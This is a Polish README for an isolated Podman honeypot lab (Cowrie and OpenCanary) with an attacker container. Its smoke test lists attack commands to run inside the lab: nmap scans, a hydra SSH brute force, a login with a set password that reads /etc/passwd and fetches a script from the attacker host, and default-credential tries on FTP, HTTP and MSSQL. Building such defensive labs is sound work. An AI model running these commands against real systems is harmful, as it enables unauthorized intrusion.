# Honeypot w odizolowanym laboratorium (Podman)

## Wymagania
- Podman >= 4.3 (rootless), `podman-compose` >= 1.0 (`pip install podman-compose`)

## Start
```bash
podman-compose up -d --build
podman-compose ps
```

## Adresy w sieci labnet (10.66.0.0/24, internal)
| Host | IP | Udaje |
|---|---|---|
| hp-cowrie (srv-backup01) | 10.66.0.10 | Linux: SSH 22, Telnet 23 |
| hp-opencanary (WS-KSIEG-01) | 10.66.0.20 | Windows: FTP 21, HTTP 80 (IIS), MSSQL 1433, RDP 3389 |
| hp-attacker | 10.66.0.100 | kontrolowane zrodlo ruchu |

## Test dymny
```bash
podman-compose exec attacker bash

# izolacja - ma NIE dzialac
curl -m 5 https://example.com || echo "OK: brak internetu"

# skan
nmap -sV 10.66.0.10 10.66.0.20

# brute force SSH (jedno poprawne konto: admin / Backup2024!)
hydra -L /wordlists/users.txt -P /wordlists/passwords.txt -t 4 ssh://10.66.0.10

# sesja "po wlamaniu"
sshpass -p 'Backup2024!' ssh -o StrictHostKeyChecking=no admin@10.66.0.10 \
  'uname -a; id; cat /etc/passwd; wget http://10.66.0.100/x.sh'

# uslugi "Windows"
curl -s -u admin:admin http://10.66.0.20/ -o /dev/null -w '%{http_code}\n'
lftp -u admin,admin -e 'ls; bye' 10.66.0.20
tsql -H 10.66.0.20 -p 1433 -U sa -P sa
nmap -p 3389 --script rdp-ntlm-info 10.66.0.20
```

## Logi (na hoscie)
- Cowrie: `logs/cowrie/log/cowrie.json` (JSON lines; zdarzenia `cowrie.login.failed`, `cowrie.login.success`, `cowrie.command.input`, ...)
- Cowrie, nagrania sesji: `logs/cowrie/lib/tty/` (odtwarzanie: `podman exec hp-cowrie bin/playlog var/lib/cowrie/tty/<plik>`)
- OpenCanary: `logs/opencanary/opencanary.log` (JSON lines; pole `logtype` = typ zdarzenia)

Na zywo: `tail -f logs/cowrie/log/cowrie.json | jq -c '{t:.timestamp,e:.eventid,src:.src_ip,u:.username,p:.password,cmd:.input}'`

## Reset danych
```bash
podman-compose down
find logs -type f ! -name .gitkeep -delete
```
